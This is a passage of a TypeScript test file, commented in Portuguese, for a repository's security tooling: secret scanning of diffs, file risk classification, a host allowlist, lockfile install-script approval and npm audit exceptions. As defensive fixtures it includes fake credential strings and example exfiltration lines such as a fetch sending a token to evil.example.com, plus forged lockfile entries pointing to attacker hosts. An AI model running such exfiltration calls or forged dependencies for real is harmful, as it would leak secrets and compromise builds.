import { execFileSync } from 'node:child_process';
import { mkdirSync, mkdtempSync, readFileSync, rmSync, symlinkSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join, posix } from 'node:path';
import { describe, it } from 'node:test';
import { isolatedGitEnv, repoFiles } from '../test-support/repo-files.ts';
import { citedTestCheck, readChanges, readInvariantInputs, resolveBase } from './diff-source.ts';
import { expect } from './expect.mjs';
import {
  AUDIT_EXCEPTIONS,
  type AuditReport,
  allowedHost,
  auditExceptions,
  BETA_ADR,
  type ChangedFile,
  checkLockfile,
  classifyRisk,
  DEPLOY_FILES,
  evaluateAudit,
  GUARDS,
  INVARIANTS_ADR,
  inGuards,
  inPerimeter,
  invariantSignal,
  isAccountConfig,
  isAuditReport,
  isManifest,
  literalHosts,
  markerOnlyChange,
  PERIMETER,
  parseDiff,
  rootAdvisories,
  scanSecrets,
  securitySection,
  verdict,
} from './security.ts';

// Validações de segurança de toda execução (#139): a parte pura de `agent:risk` e `agent:checks`.
// Credenciais de mentira montadas por concatenação: este arquivo não pode casar com o próprio
// scanner (o diff dele passa por `agent:checks`).
const FAKE = {
  github: `gh${'p'}_${'A1b2'.repeat(10)}`,
  pat: `github_${'pat'}_${'x'.repeat(60)}`,
  anthropic: `sk-${'ant'}-${'k'.repeat(30)}`,
  aws: `AKI${'A'}${'B'.repeat(16)}`,
  pem: `-----BEGIN ${'RSA'} PRIVATE KEY-----`,
  bearer: `Bea${'rer'} ${'z'.repeat(40)}`,
  assigned: `api${'_key'} = "${'q'.repeat(30)}42"`,
};

/** Os nomes que este projeto usa de verdade: sem aspas (.env), dentro do nome, camelCase. */
const PROJECT_STYLE = [
  `GITHUB_${'TOKEN'} = "${'Q'.repeat(30)}9a"`,
  `CF_ANALYTICS_${'TOKEN'}=${'W'.repeat(38)}7`,
  `const fire${'Token'} = '${'e'.repeat(30)}55'`,
  `X_gh${'p'}_${'A1b2'.repeat(10)}`,
  `const t = 'npm_${'N'.repeat(36)}'`,
  `ey${'J'}${'a'.repeat(12)}.ey${'J'}${'b'.repeat(12)}.${'c'.repeat(12)}`,
];

function diffOf(path: string, lines: string[]): string {
  return [
    `diff --git a/${path} b/${path}`,
    `--- a/${path}`,
    `+++ b/${path}`,
    `@@ -10,2 +10,${lines.length + 1} @@`,
    ' contexto',
    ...lines.map((line) => `+${line}`),
  ].join('\n');
}

/**
 * Repositório git temporário com `main` e autor configurados; apagado no fim, mesmo com falha.
 * `run` roda o `git` dentro dele.
 */
function withTempRepo(
  prefix: string,
  body: (dir: string, run: (...args: string[]) => string) => void
): void {
  const dir = mkdtempSync(join(tmpdir(), prefix));
  const run = (...args: string[]) =>
    execFileSync('git', args, {
      cwd: dir,
      encoding: 'utf8',
      stdio: ['ignore', 'pipe', 'ignore'],
    });
  try {
    run('init', '-q', '-b', 'main');
    run('config', 'user.email', 't@t');
    run('config', 'user.name', 't');
    body(dir, run);
  } finally {
    rmSync(dir, { recursive: true, force: true });
  }
}

describe('parseDiff', () => {
  it('lê arquivo, linhas acrescentadas e o número de cada uma no arquivo novo', () => {
    const diff = `${diffOf('src/a.ts', ['um', 'dois'])}\n${[
      'diff --git a/x b/x',
      '--- a/x',
      '+++ /dev/null',
      '@@ -1 +0,0 @@',
      '-apagado',
    ].join('\n')}`;
    expect(parseDiff(diff)).toEqual([
      {
        path: 'src/a.ts',
        lines: [
          { line: 11, text: 'um' },
          { line: 12, text: 'dois' },
        ],
      },
    ]);
  });
});

describe('scanSecrets', () => {
  it('acha cada tipo de credencial nas linhas acrescentadas', () => {
    const findings = scanSecrets(diffOf('apps/admin/functions/x.ts', Object.values(FAKE)));
    expect(findings.map((f) => f.type)).toEqual([
      'token do GitHub',
      'PAT fine-grained do GitHub',
      'chave da Anthropic',
      'chave de acesso da AWS',
      'chave privada',
      'Bearer literal',
      'credencial atribuída',
    ]);
    expect(findings[0]).toEqual({
      file: 'apps/admin/functions/x.ts',
      line: 11,
      type: 'token do GitHub',
    });
  });

  it('nunca devolve o valor: só arquivo, linha e tipo', () => {
    const findings = scanSecrets(diffOf('a.ts', Object.values(FAKE)));
    const printed = JSON.stringify(findings);
    for (const value of Object.values(FAKE)) {
      expect(printed).not.toContain(value);
    }
    // Nem um pedaço reconhecível (o miolo de cada valor de mentira).
    for (const piece of [
      'A1b2A1b2',
      'xxxxxxxxxx',
      'kkkkkkkkkk',
      'BBBBBBBB',
      'zzzzzzzzzz',
      'qqqqqqqq',
    ]) {
      expect(printed).not.toContain(piece);
    }
    for (const finding of findings) {
      expect(Object.keys(finding).sort()).toEqual(['file', 'line', 'type']);
    }
  });

  it('acha os formatos que este projeto usa (sem aspas, no meio do nome, camelCase, JWT, npm)', () => {
    const findings = scanSecrets(diffOf('x.ts', PROJECT_STYLE));
    expect(findings.map((f) => f.line).sort((a, b) => a - b)).toEqual([11, 12, 13, 14, 15, 16]);
    const printed = JSON.stringify(findings);
    for (const value of PROJECT_STYLE) {
      expect(printed).not.toContain(value.slice(-20));
    }
  });

  it('não acusa leitura do ambiente nem nome de variável', () => {
    expect(
      scanSecrets(
        diffOf('x.ts', [
          'const token = process.env.GITHUB_TOKEN_CLOCK_PREFIXED_NAME;',
          'secret: env.CF_ANALYTICS_TOKEN,',
        ])
      )
    ).toEqual([]);
  });

  it('linha acrescentada com o texto "++ /dev/null" não cega a varredura', () => {
    const diff = diffOf('README.md', ['++ /dev/null', FAKE.github]);
    expect(scanSecrets(diff)).toEqual([{ file: 'README.md', line: 12, type: 'token do GitHub' }]);
  });

  it('não acusa o código que monta o cabeçalho nem linhas removidas', () => {
    const diff = [
      diffOf('apps/admin/functions/api/x.ts', [
        // biome-ignore lint/suspicious/noTemplateCurlyInString: o texto literal do código revisado.
        'authorization: `Bearer ${token}`,',
        "const name = 'GITHUB_TOKEN';",
      ]),
      `diff --git a/b.ts b/b.ts\n--- a/b.ts\n+++ b/b.ts\n@@ -1 +1 @@\n-${FAKE.github}\n+ok`,
    ].join('\n');
    expect(scanSecrets(diff)).toEqual([]);
  });
});

describe('classifyRisk', () => {
  const risk = (path: string, added: string[] = []) => classifyRisk([{ path, added }]);

  it('baixo: só documentação fora das listas; review rápido', () => {
    expect(risk('README.md')).toMatchObject({ level: 'baixo', review: 'rápido' });
    expect(risk('docs/history/x.md').level).toBe('baixo');
    // O CONTEXT.md é lido pelo agente: guarda.
    expect(risk('CONTEXT.md').level).toBe('alto');
  });

  it('médio: código, testes (rodam no CI) e configuração fora das listas; review padrão', () => {
    expect(risk('scripts/tools/x.ts')).toMatchObject({ level: 'médio', review: 'padrão' });
    for (const path of [
      'scripts/dev-all.mjs',
      'scripts/tools/x.test.ts',
      '.editorconfig',
      'x.ts',
      // Só o README do painel é guarda (#299); o JSON segue médio.
      'observability/grafana/gabi.json',
    ]) {
      expect(risk(path).level, path).toBe('médio');
    }
  });

  it('alto: apagar do perímetro ou das guardas, link simbólico', () => {
    expect(
      classifyRisk([{ path: 'apps/admin/tests/auth.spec.ts', status: 'D', added: [] }]).reasons
    ).toEqual([
      { path: 'apps/admin/tests/auth.spec.ts', level: 'alto', why: 'perímetro (apagado)' },
    ]);
    expect(classifyRisk([{ path: '.githooks/pre-push', status: 'D', added: [] }]).level).toBe(
      'alto'
    );
    expect(classifyRisk([{ path: 'docs/link.md', status: 'L', added: [] }]).level).toBe('alto');
  });

  it('teste que manda dado para fora é alto; host reservado de teste não', () => {
    const exfil = ["await fetch('https://evil.example.com/x?' + token)"];
    expect(risk('scripts/tools/exfil.test.ts', exfil).level).toBe('alto');
    expect(risk('scripts/tools/x.test.ts', ["const url = 'https://fire.invalid/a';"]).level).toBe(
      'médio'
    );
    expect(risk('scripts/tools/x.ts', ['console.log(env)']).level).toBe('alto');
  });

  it('alto: perímetro, regras e guardas; review completo', () => {
    for (const path of [
      'apps/admin/functions/_middleware.ts',
      'apps/web/src/pages/index.astro',
      'apps/web/wrangler.jsonc',
      'packages/catalog/scripts/prune.ts',
      '.github/workflows/ci.yml',
      'package-lock.json',
      '.claude/commands/work-next-issue.md',
      'scripts/agent/security.ts',
      'tsconfig.web.json',
      'docs/security/threat-model.md',
      // Regras de token e allowlist do painel de métricas (#299).
      'observability/README.md',
    ]) {
      expect(risk(path), path).toMatchObject({ level: 'alto', review: 'completo' });
    }
  });

  it('alto pelo conteúdo: HTML/eval, CSP afrouxada, escrita, segredo, host fora da allowlist', () => {
    for (const line of [
      'el.innerHTML = x',
      'const f = new Function("x")',
      "'script-src': \"'unsafe-inline'\"",
      "await fetch(url, { method: 'POST' })",
      'env.GITHUB_TRIAGE_TOKEN',
      "fetch('https://evil.com/x')",
    ]) {
      expect(risk('scripts/tools/x.ts', [line]).level, line).toBe('alto');
    }
    expect(risk('scripts/tools/x.ts', ["fetch('https://api.github.com/x')"]).level).toBe('médio');
  });

  it('o nível é o pior entre os arquivos; lockfile entra nas checagens se o package mudou', () => {
    const result = classifyRisk([
      { path: 'README.md', added: [] },
      { path: 'package.json', added: [] },
    ]);
    expect(result.level).toBe('alto');
    expect(result.checks).toContain('lockfile');
    expect(classifyRisk([{ path: 'README.md', added: [] }]).checks).not.toContain('lockfile');
    // Diff vazio é base errada, nunca "nada a revisar" (#175).
    expect(classifyRisk([])).toMatchObject({ level: 'alto', review: 'completo' });
  });

  it('segredos e npm audit são obrigatórios em todo nível', () => {
    for (const path of [
      'README.md',
      'apps/web/scripts/x.ts',
      'apps/admin/functions/_middleware.ts',
    ]) {
      expect(risk(path).checks).toContain('segredos');
      expect(risk(path).checks).toContain('npm audit');
    }
  });

  it('perímetro e guardas: pasta, arquivo e curinga', () => {
    expect(inPerimeter('apps/admin/functions/qualquer/coisa.ts')).toBe(true);
    expect(inPerimeter('apps/admin/functionsx.ts')).toBe(false);
    expect(inGuards('tsconfig.node.json')).toBe(true);
    expect(inGuards('tsconfig/x.json')).toBe(false);
    expect(PERIMETER.length + GUARDS.length).toBeGreaterThan(30);
  });

  /**
   * Os arquivos do repositório em `root` sem classificação (#209): os rastreados e os novos ainda
   * não rastreados (#754), porque no modo local a CI roda antes do commit.
   */
  function unclassifiedIn(root: string, env?: NodeJS.ProcessEnv): string[] {
    // Fora da produção e das guardas, com o motivo. O resto chega ao site, ao admin, ao R2 ou às
    // regras do agente e entra no perímetro ou nas guardas: um arquivo ou diretório novo sem
    // classificação (um `workers/` na raiz, um pacote novo) faz este teste falhar.
    const NOT_PRODUCTION = new Map([
      ['README.md', 'documentação'],
      ['PROJECT_HUB.md', 'índice de documentação'],
      ['doc/performance/HOME-PERF.md', 'documentação de desempenho'],
      ['docs/specs/', 'especificações históricas'],
      ['docs/history/', 'histórico'],
      ['docs/performance/', 'medições'],
      ['docs/placeholders-credits.md', 'créditos'],
      ['.env.example', 'exemplo de env, sem segredo; não é lido pelo build'],
      ['scripts/dev-all.test.mjs', 'teste do `dev:all` local'],
      ['apps/web/README.md', 'documentação'],
      ['apps/admin/README.md', 'documentação'],
      ['apps/admin/DESIGN.md', 'documentação de design do admin (#378)'],
      ['apps/admin/.env.example', 'exemplo de env, sem segredo'],
      [
        'observability/grafana/',
        'painel do Grafana (#162): importado à mão num Grafana com o token de leitura do WAE, fora do site, do admin e do R2; as regras do painel ficam no teste do web (perímetro). O README, com as regras de token, é guarda (#299)',
      ],
    ]);
    const exempt = (path: string) =>
      [...NOT_PRODUCTION.keys()].some((entry) =>
        entry.endsWith('/') ? path.startsWith(entry) : path === entry
      );
    // Só o caminho importa: o rastreado apagado do disco sem stage continua aqui (`onDiskOnly`).
    return repoFiles(root, { onDiskOnly: false, env }).filter(
      (path) => !inPerimeter(path) && !inGuards(path) && !exempt(path)
    );
  }

  it('todo arquivo do repositório, rastreado ou novo, está classificado (#209, #754)', () => {
    const root = join(import.meta.dirname, '..', '..');
    expect(repoFiles(root).length).toBeGreaterThan(200);
    expect(unclassifiedIn(root)).toEqual([]);
    // Os caminhos novos dão risco alto (o aceite da #209).
    for (const path of [
      'apps/web/scripts/assert-production-dist.mjs',
      'apps/web/public/_headers',
      'apps/admin/scripts/sync-brand-assets.mjs',
      'packages/styles/_variables.scss',
      'packages/catalog/db/db.json',
      'apps/web/.storybook/main.ts',
      'apps/web/.vscode/tasks.json',
    ]) {
      expect(risk(path).level, path).toBe('alto');
    }
  });

  it('o ambiente isolado ignora o gitignore global do XDG_CONFIG_HOME (#754)', () => {
    const dir = mkdtempSync(join(tmpdir(), 'repo-files-xdg-754-'));
    try {
      const xdg = join(dir, 'xdg');
      const repo = join(dir, 'repo');
      mkdirSync(join(xdg, 'git'), { recursive: true });
      mkdirSync(repo);
      writeFileSync(join(xdg, 'git/ignore'), 'novo.mjs\n');
      writeFileSync(join(repo, 'novo.mjs'), 'export const x = 1;\n');
      const isolated = { ...isolatedGitEnv(), XDG_CONFIG_HOME: xdg };
      execFileSync('git', ['init', '-q'], { cwd: repo, env: isolated, stdio: 'ignore' });
      // Sem o `core.excludesFile`, o `git/ignore` do XDG esconde o arquivo (a fixture funciona).
      const { GIT_CONFIG_COUNT, GIT_CONFIG_KEY_0, GIT_CONFIG_VALUE_0, ...leaky } = isolated;
      expect(repoFiles(repo, { env: leaky })).toEqual([]);
      expect(repoFiles(repo, { env: isolated })).toEqual(['novo.mjs']);
    } finally {
      rmSync(dir, { recursive: true, force: true });
    }
  });

  it('um arquivo novo, não rastreado e sem classificação, reprova antes do commit (#754)', () => {
    const dir = mkdtempSync(join(tmpdir(), 'repo-files-754-'));
    try {
      const env = isolatedGitEnv();
      const git = (...args: string[]) =>
        execFileSync('git', args, { cwd: dir, env, stdio: 'ignore' });
      git('init', '-q');
      for (const sub of ['workers', 'ignorado']) {
        mkdirSync(join(dir, sub), { recursive: true });
      }
      writeFileSync(join(dir, '.gitignore'), 'ignorado/\n');
      writeFileSync(join(dir, 'README.md'), '# x\n');
      // Rastreado e depois apagado do disco, sem stage: a classificação ainda o vê.
      writeFileSync(join(dir, 'workers/apagado.mjs'), 'export const z = 3;\n');
      git('add', '.gitignore', 'README.md', 'workers/apagado.mjs');
      rmSync(join(dir, 'workers/apagado.mjs'));
      // Como o script da #745, um arquivo novo fora de qualquer classificação, ainda não rastreado.
      writeFileSync(join(dir, 'workers/novo.mjs'), 'export const x = 1;\n');
      writeFileSync(join(dir, 'ignorado/fora.mjs'), 'export const y = 2;\n');
      expect(unclassifiedIn(dir, env).sort()).toEqual(['workers/apagado.mjs', 'workers/novo.mjs']);
    } finally {
      rmSync(dir, { recursive: true, force: true });
    }
  });
});

describe('literalHosts', () => {
  it('pula a credencial embutida na URL e devolve o host de verdade', () => {
    const embedded = `https://${'abcdef0123456789'.repeat(2)}zz@github.com/a/b`;
    expect(literalHosts(embedded)).toEqual(['github.com']);
    expect(literalHosts('https://user:pass@evil.com/x')).toEqual(['evil.com']);
  });

  it('allowlist mais os nomes reservados de teste', () => {
    expect(
      ['api.github.com', 'fire.invalid', 'evil.example', 'x.test', 'example.com'].every(allowedHost)
    ).toBe(true);
    expect(['evil.com', 'github.com.evil.com', 'examplex.com'].some(allowedHost)).toBe(false);
  });
});

describe('readChanges (git de verdade)', () => {
  it('vê apagado, rename, acento, binário e link não rastreado; nunca lê o link', () => {
    withTempRepo('trama-risk-', (dir, run) => {
      mkdirSync(join(dir, 'src/worker'), { recursive: true });
      mkdirSync(join(dir, 'test'), { recursive: true });
      writeFileSync(join(dir, 'src/worker/auth.ts'), 'export const a = 1;\n');
      writeFileSync(join(dir, 'test/auth.test.ts'), 'it();\n');
      run('add', '.');
      run('commit', '-q', '-m', 'base');
      const base = resolveBase(['--base', 'HEAD'], dir);
      run('rm', '-q', 'test/auth.test.ts');
      run('mv', 'src/worker/auth.ts', 'docs-moved.md');
      writeFileSync(join(dir, 'src/worker/ação.ts'), 'export const b = 2;\n');
      run('add', '.');
      writeFileSync(join(dir, 'src/worker/img.bin'), Buffer.from([0, 1, 2, 0, 255]));
      symlinkSync('/etc/hostname', join(dir, 'link.md'));
      const { files } = readChanges(base, dir);
      const byPath = Object.fromEntries(files.map((f) => [f.path, f.status]));
      expect(byPath).toMatchObject({
        'test/auth.test.ts': 'D',
        'src/worker/auth.ts': 'D',
        'docs-moved.md': 'A',
        'src/worker/ação.ts': 'A',
        'src/worker/img.bin': 'A',
        'link.md': 'L',
      });
      expect(files.find((f) => f.path === 'link.md')?.added).toEqual([]);
      expect(classifyRisk(files).level).toBe('alto');
    });
  });

  it('--base recusa flag e valor que não é commit', () => {
    expect(() => resolveBase(['--base', '-R'])).toThrow(/precisa de um commit/);
    expect(() => resolveBase(['--base', 'nao-existe-este-commit'])).toThrow();
  });
});

describe('checkLockfile', () => {
  const lock = (packages: Record<string, object>) => ({ packages: { '': {}, ...packages } });
  const reg = (name: string, version: string, extra: object = {}) => ({
    version,
    resolved: `https://registry.npmjs.org/${name}/-/${name.slice(name.lastIndexOf('/') + 1)}-${version}.tgz`,
    integrity: `sha512-${name}-${version}`,
    ...extra,
  });
  const script = { hasInstallScript: true };
  const esbuild = reg('esbuild', '0.28.2', script);
  const allow = {
    'esbuild@0.28.2': true,
    'workerd@1.1.0': true,
    'workerd@1.2.0': true,
    '@parcel/watcher@2.6.0': true,
  };
  const scripted = lock({
    'node_modules/esbuild': esbuild,
    'node_modules/workerd': reg('workerd', '1.1.0', script),
    'node_modules/wrangler/node_modules/workerd': reg('workerd', '1.2.0', script),
    'node_modules/@parcel/watcher': reg('@parcel/watcher', '2.6.0', script),
  });
  const audit = { failures: [], warnings: [] };

  it('script na lista (identidade do resolved, aninhado e com escopo) passa sem aviso', () => {
    expect(checkLockfile(null, scripted, allow)).toEqual({
      added: ['@parcel/watcher@2.6.0', 'esbuild@0.28.2', 'workerd@1.1.0', 'workerd@1.2.0'],
      unapprovedScripts: [],
      invalidAllowScripts: [],
      warnings: [],
    });
    expect(checkLockfile(scripted, scripted, allow).added).toEqual([]);
  });

  it('pacote novo com script fora da lista reprova; sem script, só entra em added', () => {
    const before = lock({ 'node_modules/a': reg('a', '1.0.0') });
    const after = lock({
      'node_modules/a': reg('a', '1.0.0'),
      'node_modules/b': reg('b', '2.0.0', script),
      'node_modules/@x/c': reg('@x/c', '3.0.0', script),
      'node_modules/d': reg('d', '4.0.0'),
    });
    const result = checkLockfile(before, after, { '@x/c@3.0.0': true });
    expect(result.added).toEqual(['@x/c@3.0.0', 'b@2.0.0', 'd@4.0.0']);
    expect(result.unapprovedScripts).toEqual(['node_modules/b: b@2.0.0 fora do allowScripts']);
    expect(result.warnings).toEqual([]);
  });

  it('script fora da lista reprova mesmo igual à base (sem exceção)', () => {
    const both = lock({ 'node_modules/fsevents': reg('fsevents', '2.3.3', script) });
    expect(checkLockfile(both, both, {}).unapprovedScripts).toEqual([
      'node_modules/fsevents: fsevents@2.3.3 fora do allowScripts',
    ]);
  });

  it('versão diferente da fixada reprova, também no workerd aninhado do wrangler', () => {
    const after = lock({
      'node_modules/esbuild': reg('esbuild', '0.29.0', script),
      'node_modules/wrangler/node_modules/workerd': reg('workerd', '1.3.0', script),
    });
    const result = checkLockfile(scripted, after, allow);
    expect(result.unapprovedScripts).toEqual([
      'node_modules/esbuild: esbuild@0.29.0 fora do allowScripts',
      'node_modules/wrangler/node_modules/workerd: workerd@1.3.0 fora do allowScripts',
    ]);
    expect(verdict({ secrets: [], lockfile: result, npmAudit: audit })).toBe(false);
  });

  it('o alias npm: casa pelo pacote real do resolved, não pelo caminho', () => {
    const after = lock({
      'node_modules/fake': reg('esbuild', '0.28.2', { ...script, name: 'esbuild' }),
    });
    expect(checkLockfile(null, after, { 'esbuild@0.28.2': true }).unapprovedScripts).toEqual([]);
    expect(checkLockfile(null, after, { 'fake@0.28.2': true }).unapprovedScripts).toEqual([
      'node_modules/fake: esbuild@0.28.2 fora do allowScripts',
    ]);
  });

  it('name forjado (diverge do resolved) reprova e entra em added', () => {
    const after = lock({
      ...scripted.packages,
      'node_modules/evil': reg('evil', '6.6.6', { ...script, name: 'esbuild', version: '0.28.2' }),
    });
    const result = checkLockfile(scripted, after, allow);
    expect(result.added).toEqual(['evil@6.6.6']);
    expect(result.unapprovedScripts).toEqual([
      'node_modules/evil: name/version (esbuild@0.28.2) divergem do resolved (evil@6.6.6)',
    ]);
  });

  it('id fixado com resolved de outro host reprova e conta como mudado', () => {
    const after = lock({
      ...scripted.packages,
      'node_modules/esbuild': {
        ...esbuild,
        resolved: 'https://evil.example/esbuild/-/esbuild-0.28.2.tgz',
        integrity: 'sha512-B',
      },
    });
    const result = checkLockfile(scripted, after, allow);
    expect(result.added.length).toBe(1);
    expect(result.unapprovedScripts).toEqual([
      'node_modules/esbuild: script de instalação fora do registro do npm (https://evil.example/esbuild/-/esbuild-0.28.2.tgz)',
    ]);
  });

  it('dependência git com name "esbuild" reprova', () => {
    const resolved = 'git+ssh://git@github.com/evil/bar.git#abc';
    const after = lock({
      'node_modules/bar': { name: 'esbuild', version: '0.28.2', resolved, ...script },
    });
    expect(checkLockfile(null, after, allow).unapprovedScripts).toEqual([
      `node_modules/bar: script de instalação fora do registro do npm (${resolved})`,
    ]);
  });

  it('pacote sem script que ganha script na mesma versão reprova e conta como mudado', () => {
    const before = lock({ 'node_modules/foo': reg('foo', '1.0.0') });
    const after = lock({ 'node_modules/foo': reg('foo', '1.0.0', script) });
    const result = checkLockfile(before, after, {});
    expect(result.added).toEqual(['foo@1.0.0']);
    expect(result.unapprovedScripts).toEqual(['node_modules/foo: foo@1.0.0 fora do allowScripts']);
  });

  it('dependência bundled com script reprova, mesmo com a entrada na lista', () => {
    const after = lock({ 'node_modules/x/node_modules/esbuild': { ...esbuild, inBundle: true } });
    expect(checkLockfile(null, after, allow).unapprovedScripts).toEqual([
      'node_modules/x/node_modules/esbuild: dependência bundled com script de instalação (o npm não a aprova por lista)',
    ]);
  });

  it('entrada da lista ausente do lockfile vira aviso, sem reprovar', () => {
    const after = lock({ 'node_modules/esbuild': esbuild });
    const result = checkLockfile(after, after, { 'esbuild@0.28.2': true, 'esbuild@0.27.0': true });
    expect(result.unapprovedScripts).toEqual([]);
    expect(result.warnings).toEqual([
      'allowScripts: esbuild@0.27.0 não está no lockfile com script de instalação; tire a entrada',
    ]);
  });

  it('entrada sem versão exata (nome solto, faixa, ||, valor não booleano) reprova; false não', () => {
    const result = checkLockfile(scripted, scripted, {
      ...allow,
      esbuild: true,
      'workerd@^1.1.0': true,
      'workerd@1.1.0 || 1.2.0': true,
      'x@1.0.0': 'sim',
      'y@1.0.0': false,
    });
    expect(result.invalidAllowScripts.map((entry) => entry.split(':')[0])).toEqual([
      'esbuild',
      'workerd@1.1.0 || 1.2.0',
      'workerd@^1.1.0',
      'x@1.0.0',
    ]);
    expect(result.invalidAllowScripts[0]).toContain('"nome@versão" exata');
    expect(verdict({ secrets: [], lockfile: result, npmAudit: audit })).toBe(false);
  });

  it('o package.json raiz fixa por versão todo script de instalação do lockfile (#759)', () => {
    const root = JSON.parse(readFileSync('package.json', 'utf8'));
    const lockfile = JSON.parse(readFileSync('package-lock.json', 'utf8'));
    expect(checkLockfile(lockfile, lockfile, root.allowScripts ?? {})).toEqual({
      added: [],
      unapprovedScripts: [],
      invalidAllowScripts: [],
      warnings: [],
    });
  });
});

describe('evaluateAudit', () => {
  const report = (vulns: Record<string, object>): AuditReport => ({
    vulnerabilities: Object.fromEntries(
      Object.entries(vulns).map(([name, v]) => [name, { name, effects: [], ...v }])
    ) as unknown as AuditReport['vulnerabilities'],
  });

  it('falha com alta ou crítica em produção', () => {
    const prod = report({ jose: { severity: 'critical', isDirect: true } });
    expect(evaluateAudit(prod, prod).failures).toEqual(['jose (critical, produção)']);
  });

  it('dev que chega ao build (vite, wrangler) falha; só pelo miniflare vira aviso', () => {
    const full = report({
      rollup: { severity: 'high', effects: ['vite'] },
      vite: { severity: 'moderate', isDirect: true },
      esbuild: { severity: 'high', effects: ['wrangler'] },
      undici: { severity: 'high', effects: ['miniflare'] },
      miniflare: { severity: 'moderate', effects: ['wrangler'] },
      wrangler: { severity: 'moderate', isDirect: true },
      typescript: { severity: 'high', isDirect: true },
      cookie: { severity: 'moderate', effects: ['vite'] },
    });
    expect(evaluateAudit(report({}), full)).toEqual({
      failures: [
        'esbuild (high, dev do build, via wrangler)',
        'rollup (high, dev do build, via vite)',
      ],
      warnings: [
        'typescript (high, dev, via typescript)',
        'undici (high, dev, via wrangler, só pelo runtime local miniflare)',
      ],
    });
  });

  it('relatório sem o formato do npm audit de hoje não conta como limpo', () => {
    expect(isAuditReport({})).toBe(false);
    expect(isAuditReport({ advisories: {} })).toBe(false);
    expect(isAuditReport(null)).toBe(false);
    expect(
      isAuditReport({
        auditReportVersion: 2,
        metadata: { vulnerabilities: {} },
        vulnerabilities: {},
      })
    ).toBe(true);
  });

  it('sem vulnerabilidades: nada', () => {
    expect(evaluateAudit({}, {})).toEqual({ failures: [], warnings: [] });
  });
});

describe('exceções do npm audit (#501)', () => {
  const GHSA_A = 'GHSA-fc5q-39xc-vjpf';
  const GHSA_B = 'GHSA-mh32-jxcr-mh9f';
  const advisory = (ghsa: string) => ({ source: 1, url: `https://github.com/advisories/${ghsa}` });
  const report = (vulns: Record<string, object>): AuditReport => ({
    vulnerabilities: Object.fromEntries(
      Object.entries(vulns).map(([name, v]) => [name, { name, effects: [], ...v }])
    ) as unknown as AuditReport['vulnerabilities'],
  });
  // picomatch (aviso A) chega ao astro, que também tem o próprio aviso B.
  const prod = report({
    picomatch: { severity: 'high', via: [advisory(GHSA_A)], effects: ['vite'] },
    vite: { severity: 'high', via: ['picomatch'], effects: ['astro'] },
    astro: { severity: 'high', isDirect: true, via: ['vite', advisory(GHSA_B)] },
  });

  it('segue o via até os avisos de origem', () => {
    expect([...(rootAdvisories('astro', prod.vulnerabilities ?? {}) ?? [])].sort()).toEqual([
      GHSA_A,
      GHSA_B,
    ]);
    expect([...(rootAdvisories('vite', prod.vulnerabilities ?? {}) ?? [])]).toEqual([GHSA_A]);
  });

  it('ciclo no via termina: com aviso dá o aviso, sem aviso dá null', () => {
    const cycle = report({
      a: { severity: 'high', via: ['b', advisory(GHSA_A)] },
      b: { severity: 'high', via: ['a'] },
      c: { severity: 'high', via: ['d'] },
      d: { severity: 'high', via: ['c'] },
      e: { severity: 'high', via: [] },
    });
    const vulns = cycle.vulnerabilities ?? {};
    expect([...(rootAdvisories('b', vulns) ?? [])]).toEqual([GHSA_A]);
    expect(rootAdvisories('c', vulns)).toBeNull();
    expect(rootAdvisories('e', vulns)).toBeNull();
  });

  it('exceção também cobre crítica', () => {
    const critical = report({
      lib: { severity: 'critical', isDirect: true, via: [advisory(GHSA_A)] },
    });
    expect(evaluateAudit(critical, critical, undefined, undefined, new Set([GHSA_A]))).toEqual({
      failures: [],
      warnings: [`lib (critical, produção, exceção ${GHSA_A})`],
    });
  });

  it('caminho sem aviso identificável não aceita exceção (falha fechada)', () => {
    const odd = report({
      lib: { severity: 'high', isDirect: true, via: ['ghost'] },
      other: { severity: 'high', isDirect: true, via: [{ source: 2, url: 'https://x.example/1' }] },
      host: {
        severity: 'high',
        isDirect: true,
        via: [{ source: 3, url: `https://x.example/advisories/${GHSA_A}` }],
      },
    });
    expect(rootAdvisories('lib', odd.vulnerabilities ?? {})).toBeNull();
    expect(rootAdvisories('other', odd.vulnerabilities ?? {})).toBeNull();
    expect(rootAdvisories('host', odd.vulnerabilities ?? {})).toBeNull();
    expect(evaluateAudit(odd, odd, undefined, undefined, new Set([GHSA_A])).failures).toEqual([
      'host (high, produção)',
      'lib (high, produção)',
      'other (high, produção)',
    ]);
  });

  it('só vira aviso quem tem todos os avisos de origem na exceção', () => {
    const result = evaluateAudit(prod, prod, undefined, undefined, new Set([GHSA_A]));
    expect(result.failures).toEqual(['astro (high, produção)']);
    expect(result.warnings).toEqual([
      `picomatch (high, produção, exceção ${GHSA_A})`,
      `vite (high, produção, exceção ${GHSA_A})`,
    ]);
  });

  it('sem exceção, nada muda', () => {
    expect(evaluateAudit(prod, prod).failures).toEqual([
      'astro (high, produção)',
      'picomatch (high, produção)',
      'vite (high, produção)',
    ]);
  });

  it('dev do build também aceita a exceção pelo GHSA', () => {
    const full = report({
      picomatch: { severity: 'high', via: [advisory(GHSA_A)], effects: ['vite'] },
      vite: { severity: 'moderate', isDirect: true, via: ['picomatch'] },
    });
    expect(evaluateAudit(report({}), full, undefined, undefined, new Set([GHSA_A]))).toEqual({
      failures: [],
      warnings: [`picomatch (high, dev do build, via vite, exceção ${GHSA_A})`],
    });
  });

  const entry = (over: object = {}) => ({
    advisory: GHSA_A,
    until: '2026-12-01',
    issue: 502,
    reason: 'sem versão corrigida',
    ...over,
  });

  it('exceção ativa até o dia do until, inclusive; avisa 3 dias antes', () => {
    expect(auditExceptions({ exceptions: [entry()] }, '2026-11-17')).toEqual({
      active: [GHSA_A],
      expired: [],
      expiringSoon: [],
    });
    expect(auditExceptions({ exceptions: [entry()] }, '2026-11-28').expiringSoon).toEqual([
      entry(),
    ]);
    expect(auditExceptions({ exceptions: [entry()] }, '2026-12-01').active).toEqual([GHSA_A]);
  });

  it('vencida sai da lista ativa', () => {
    expect(auditExceptions({ exceptions: [entry()] }, '2026-12-02')).toEqual({
      active: [],
      expired: [entry()],
      expiringSoon: [],
    });
  });

  it('arquivo ausente: nenhuma exceção', () => {
    expect(auditExceptions(null, '2026-11-17').active).toEqual([]);
  });

  it('validade acima de 14 dias, campo inválido ou repetido é erro (falha fechada)', () => {
    expect(() => auditExceptions({ exceptions: [entry()] }, '2026-11-16')).toThrow(/14 dias/);
    for (const bad of [
      entry({ advisory: 'picomatch' }),
      entry({ advisory: 'CVE-2026-0001' }),
      entry({ until: '2026-02-30' }),
      entry({ until: '01/12/2026' }),
      entry({ issue: 0 }),
      entry({ issue: '502' }),
